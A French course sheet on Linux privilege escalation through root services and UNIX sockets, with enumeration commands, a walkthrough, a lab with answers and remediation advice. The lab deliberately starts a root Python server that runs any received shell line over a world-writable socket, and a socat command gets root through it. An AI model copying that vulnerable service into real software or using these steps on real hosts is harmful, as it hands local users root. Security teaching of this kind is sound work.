# 2.6 — Services et sockets : qui écoute, et avec quels droits

> Fiche du chapitre 2.6 du module [02 — Linux : Privilege Escalation](README.md).
> Plan complet : [README.md#plan](README.md#plan).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

- lire une unité systemd et en extraire les trois champs qui décident des droits : `User`,
  `ExecStart`, `EnvironmentFile` ;
- énumérer les sockets UNIX d'une machine sans `ss` ni `lsof` ;
- décoder les droits d'un socket UNIX comme ceux d'un fichier, et repérer celui qui est ouvert à
  tout le monde ;
- exploiter un service root exposé par un socket accessible, et reconnaître celui qui ne l'est pas ;
- écrire la remédiation : groupe dédié, `0660`, et vérification du pair plutôt que confiance au
  chemin.

Sorties mesurées sur Debian (noyau 6.8), uid 10001, `sudo` disponible, **sans systemd en PID 1** —
les commandes `systemctl` y échouent, et cette fiche dit explicitement ce qui est mesuré et ce qui
est seulement décrit. Les chemins `/run/lab26/...` sont ceux du lab en fin de fiche.

## Le mécanisme

### Trois façons d'être un service

Un service root se présente de trois manières, et chacune a son mode d'énumération.

| Forme | Où le lire | Ce qui décide des droits |
| --- | --- | --- |
| `.service` systemd | `/etc/systemd/system/`, `/lib/systemd/system/` | `User=`, `ExecStart=`, `SupplementaryGroups=` |
| socket UNIX | un fichier `srwx…` dans `/run`, `/var/run`, `/tmp` | les droits du **fichier** socket |
| port TCP | `ss -lntp`, `/proc/net/tcp` | l'utilisateur du processus qui écoute |

Un service peut cumuler les trois : systemd crée le socket (`.socket`), le passe au service par
activation, et le service tourne en root. Les droits du fichier socket sont alors la seule barrière
entre un compte local et l'exécution en root.

### Le socket UNIX est un fichier, avec les droits d'un fichier

```bash
ls -l /run/lab26/
```

```text
srw-rw-rw- 1 root root 0 Dec  1 02:04 agent.sock
srw------- 1 root root 0 Dec  1 02:04 private.sock
```

`srw-rw-rw-` : tout le monde peut ouvrir. `srw-------` : root seul. Le `s` initial dit « socket » ;
le reste se lit exactement comme un fichier ordinaire. C'est toute l'idée du chapitre : la
permission du nœud décide **qui peut se connecter**, et le processus en face décide **ce qu'il fait
de la connexion**.

```mermaid
flowchart LR
    A["compte local<br/>uid 10001"] -->|"connect()"| B{"mode du nœud<br/>srw-rw-rw- ?"}
    B -->|oui| C["service root<br/>lit la requête"]
    B -->|non, srw-------| D["EACCES<br/>Permission denied"]
    C --> E["exécute avec euid 0"]
    E --> F["réponse au client"]
```

### Un socket n'est pas une porte ouverte par nature

La plupart des sockets UNIX de `/run` sont en `0660` avec un groupe dédié — `docker`, `postgres`,
`systemd-journal` — et la question devient « suis-je membre de ce groupe ? ». Un socket en `0666`
n'est pas une erreur de conception rare : c'est la signature d'un service écrit à la main, d'un
agent d'administration, ou d'un conteneur lancé sans réfléchir.

## Énumération manuelle

### 1. Les services, quand systemd répond

```bash
systemctl list-units --type=service --state=running
systemctl cat cron.service
```

Quand systemd est en PID 1, ces deux commandes donnent la liste et le contenu. Quand il ne l'est
pas, la seconde échoue — et l'échec est une information :

```bash
systemctl cat cron.service
```

```text
System has not been booted with systemd as init system (PID 1). Can't operate.
Failed to connect to system scope bus via local transport: Host is down
```

Le repli est la lecture des fichiers, qui marche partout :

```bash
grep -l '^ExecStart' /etc/systemd/system/*.service /lib/systemd/system/*.service | head
sed -n '1,12p' /lib/systemd/system/cron.service
```

```text
[Unit]
Description=Regular background program processing daemon
After=remote-fs.target nss-user-lookup.target

[Service]
EnvironmentFile=-/etc/default/cron
ExecStart=/usr/sbin/cron -f $EXTRA_OPTS
Restart=on-failure
```

Trois lignes à retenir : `ExecStart` (le binaire, et donc ses droits), `User` (absent = root),
`EnvironmentFile` (un fichier de secrets, souvent en 640 root:root, parfois en 644). Le `-` devant
le chemin dit « ne pas échouer si le fichier manque », pas « ignorer son contenu ».

### 2. Les sockets UNIX, sans `ss` ni `lsof`

```bash
find /run /var/run /tmp -maxdepth 3 -type s 2>/dev/null -exec ls -l {} \; | head
```

```text
srw-rw-rw- 1 root root 0 Dec  1 02:04 /run/lab26/agent.sock
srw------- 1 root root 0 Dec  1 02:04 /run/lab26/private.sock
```

`socket` n'est pas toujours installé (le fichier de socket l'est). `ss` et `lsof` manquent aussi sur
les images minimales — c'est le cas de la sandbox de ce cours :

```bash
command -v ss lsof || echo 'ss et lsof absents'
```

```text
ss et lsof absents
```

Le noyau expose alors la même information dans `/proc` : `/proc/net/unix` pour les sockets UNIX,
`/proc/net/tcp` pour TCP. Les chemins y figurent en clair.

```bash
grep lab26 /proc/net/unix
```

```text
0000000000000000: 00000002 00000000 00010000 0001 01 2681929 /run/lab26/private.sock
0000000000000000: 00000002 00000000 00010000 0001 01 2682901 /run/lab26/agent.sock
```

### 3. Qui écoute, et sous quel compte

```bash
ps -eo user,pid,cmd | grep -E 'socat|python|node|java' | grep -v grep
```

Le compte de la première colonne est celui qui décide : un socket en `0666` tenu par root est une
escalade, le même tenu par moi ne vaut rien. Sur TCP, `/proc/net/tcp` donne l'uid du propriétaire
dans la colonne `uid` — l'équivalent de `ss -lntp` quand `ss` est absent.

### 4. Le reste de la surface

- **`EnvironmentFile`** d'un service : souvent le seul endroit où le mot de passe de la base est en
  clair (chapitre 2.7).
- **Unités modifiables** : `find /etc/systemd/system -writable`.
- **`ExecStart` vers un script modifiable** : le cas A du chapitre 2.5, appliqué à un service.
- **Sockets de conteneur** : `docker.sock`, `containerd.sock`, `podman.sock` — un socket docker en
  `0660 root:docker` équivaut à root pour tout membre du groupe (chapitre 2.9).

## Exploitation pas à pas

### Cas A — une unité root qui appelle un script modifiable

Le service est en root, l'`ExecStart` pointe vers `/opt/privlab26/scripts/report.sh`, et ce script
est en `rwxrwxrwx` :

```bash
cat /etc/systemd/system/rapport.service
ls -l /opt/privlab26/scripts/report.sh
```

```text
[Service]
Type=oneshot
User=root
ExecStart=/opt/privlab26/scripts/report.sh
-rwxrwxrwx 1 root root 49 Dec  1 02:15 /opt/privlab26/scripts/report.sh
```

L'exploitation est l'écriture du script, puis un déclenchement — `systemctl start rapport.service`
et non « attendre demain ». Sur cette sandbox, systemd n'étant pas PID 1, je ne peux pas déclencher
le service : le mécanisme est décrit, pas mesuré, et je l'assume plutôt que d'inventer une sortie.
Sur une machine normale, la preuve tient dans un fichier écrit par le script.

### Cas B — un socket UNIX en `0666` tenu par root

C'est le cas mesuré. Le service accepte une ligne sur `/run/lab26/agent.sock` et l'exécute. Depuis
mon compte, sans aucun droit particulier :

```bash
printf 'id\n' | socat - UNIX-CONNECT:/run/lab26/agent.sock
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Une connexion, une ligne, et la réponse dit root. Il n'y a pas eu d'exploit au sens mémoire : le
service **offre** l'exécution, et le mode du nœud autorise tout le monde à frapper. Ce genre de
service existe en vrai sous les noms d'agent d'administration, de démon de sauvegarde, ou de
« helper » écrit à la va-vite pour un conteneur.

### Cas C — le socket fermé, et ce qu'il faut pour l'ouvrir

```bash
printf 'id\n' | socat - UNIX-CONNECT:/run/lab26/private.sock
```

```text
socat[27497] E connect(, AF=1 "/run/lab26/private.sock", 25): Permission denied
```

`EACCES` : le nœud est en `0600 root root`. La leçon n'est pas « impasse » mais « il me manque un
droit » : si le nœud était en `0660 root:labgrp`, il suffirait d'appartenir à `labgrp`. C'est
exactement le modèle de `docker.sock`, et c'est pourquoi l'énumération des groupes
(`id`, `getent group labgrp`) complète celle des sockets.

### Ce qui ne marche pas

- **Un socket en `0666` dont le service vérifie l'uid du pair.** Certains services appellent
  `SO_PEERCRED` et refusent tout autre compte que root : le mode ouvert ne suffit pas.
- **Un socket supprimé mais un processus vivant.** Le nœud disparaît, la connexion existante tient ;
  `find -type s` ne montre plus rien alors que le service tourne.
- **Un socket dans un conteneur.** `/run` du conteneur n'est pas `/run` de l'hôte : un socket
  `0666` à l'intérieur ne donne pas root à l'extérieur, sauf montage explicite.
- **Un service qui n'écoute pas encore.** L'unité existe, le socket n'est créé qu'au démarrage :
  `systemctl status` avant de conclure.

## Remédiation

**`0660` et un groupe dédié, jamais `0666`.** Un service qui n'a aucune raison d'être joignable par
tous les comptes locaux se protège par un groupe (`labgrp`, `docker`, `postgres`). Le groupe se
gère comme un privilège : `getent group`, revue des membres, pas d'ajout « temporaire ».

**Le mode se règle dans l'unité, pas à la main.** Avec l'activation par socket, c'est systemd qui
crée le nœud : le corriger à coups de `chmod` ne survit pas au redémarrage. Le réglage vit dans
l'unité `.socket` — `ListenStream=`, `SocketMode=0660`, `SocketGroup=app` — et un `chmod` manuel
sur un nœud recréé à chaque démarrage est le symptôme d'une unité mal configurée.

**Vérifier le pair, pas seulement le chemin.** Un service qui exécute des commandes doit contrôler
`SO_PEERCRED` (uid, pid) et refuser ce qui n'est pas attendu. Le mode du fichier protège de la
connexion, pas de l'usage.

**Sandboxer l'unité.** En systemd :

```ini
[Service]
User=app
NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
RestrictAddressFamilies=AF_UNIX
CapabilityBoundingSet=
```

Un service qui n'a pas besoin de root ne doit pas tourner en root — le meilleur correctif d'un
socket `0666` root est souvent `User=app` plus un socket dans `/run/app/`.

**Ne pas monter `docker.sock` dans un conteneur** pour « aller vite » : c'est un socket root en
`0660` donné au processus, donc root sur l'hôte.

**Inventorier.** `find /run -type s -perm -o+w` en conformité, et un contrôle des `EnvironmentFile`
en 644. Un socket ouvert est facile à oublier parce qu'il n'apparaît dans aucun `ls` de répertoire
applicatif.

## Lab — deux sockets, un seul parle

**But** : distinguer un socket exploitable d'un socket fermé, et prouver l'exécution root par le
premier.

**Mise en place** — conteneur ou VM jetable uniquement : le lab lance deux services root qui
exécutent des commandes. Jamais sur la machine hôte.

```bash
sudo apt-get install -y socat
sudo rm -rf /run/lab26
cat > /tmp/agent26.py <<'EOF'
import os, socket, subprocess
PATH = "/run/lab26/agent.sock"
os.makedirs(os.path.dirname(PATH), exist_ok=True)
server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind(PATH)
os.chmod(PATH, 0o666)
server.listen(5)
while True:
    conn, _ = server.accept()
    cmd = conn.makefile("rwb").readline().decode()
    out = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    conn.sendall((out.stdout + out.stderr).encode())
    conn.close()
EOF
sed 's#/agent.sock#/private.sock#; s#0o666#0o600#' /tmp/agent26.py > /tmp/private26.py
sudo nohup python3 /tmp/agent26.py >/dev/null 2>&1 &
sudo nohup python3 /tmp/private26.py >/dev/null 2>&1 &
sleep 2
ls -l /run/lab26/
```

**Questions**

1. Combien de sockets dans `/run/lab26`, et lequel est joignable par un compte non privilégié ?
   Donne deux commandes différentes qui répondent.
2. Prouve que le socket ouvert exécute en root, puis explique pourquoi ce n'est pas une faille du
   noyau.
3. Le second socket refuse la connexion. Quel droit précis manque, et comment le vérifier sans
   tenter la connexion ?
4. Le service pourrait vérifier l'identité du client. Quelle fonction noyau le permet, et pourquoi
   le mode `0666` ne suffit-il pas à conclure ?

<details>
<summary>Correction</summary>

**Question 1** — par le système de fichiers et par `/proc` :

```bash
ls -l /run/lab26/
grep lab26 /proc/net/unix
```

```text
srw-rw-rw- 1 root root 0 Dec  1 02:04 agent.sock
srw------- 1 root root 0 Dec  1 02:04 private.sock
0000000000000000: 00000002 00000000 00010000 0001 01 2681929 /run/lab26/private.sock
0000000000000000: 00000002 00000000 00010000 0001 01 2682901 /run/lab26/agent.sock
```

`agent.sock` est en `0666` : joignable par tous. `private.sock` en `0600` : root seul.

**Question 2 — l'exécution root :**

```bash
printf 'id\n' | socat - UNIX-CONNECT:/run/lab26/agent.sock
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Le serveur tourne en root (lancé par `sudo`) et exécute la ligne reçue : c'est une
fonctionnalité, pas une faille du noyau. Le défaut est dans la conception du service — accepter des
commandes et laisser le nœud ouvert à tous.

**Question 3 — le droit manquant :**

```bash
printf 'id\n' | socat - UNIX-CONNECT:/run/lab26/private.sock
```

```text
socat[27497] E connect(, AF=1 "/run/lab26/private.sock", 25): Permission denied
```

Il manque le droit d'**écriture** sur le nœud (un socket se connecte en écriture). Sans tenter la
connexion : `ls -l` montre `srw-------` et `namei -l /run/lab26/private.sock` confirme les droits du
chemin complet, répertoire compris.

**Question 4 — `SO_PEERCRED` :**

Le serveur peut appeler `getsockopt(fd, SOL_SOCKET, SO_PEERCRED, …)` et obtenir l'uid, le gid et le
pid du client. Un mode `0666` dit seulement « la connexion est autorisée » ; il ne dit pas que le
service doit obéir. La bonne remédiation combine les deux : `0660` avec un groupe dédié, **et**
contrôle du pair si le service exécute quelque chose.

**Nettoyage** :

```bash
sudo pkill -f 'agent26.py|private26.py'
sudo rm -rf /run/lab26 /tmp/agent26.py /tmp/private26.py
```

</details>

## Ce qu'il faut retenir

Un service root se lit dans son unité (`User`, `ExecStart`, `EnvironmentFile`) et se joint par un
nœud dont les droits sont ceux d'un fichier. Un socket `0666` tenu par root est une exécution root
offerte ; un socket `0660` déplace la question vers l'appartenance à un groupe. Sans systemd en PID
1, `systemctl` échoue : les fichiers d'unités et `/proc/net/unix` restent lisibles, et c'est
suffisant pour trier.
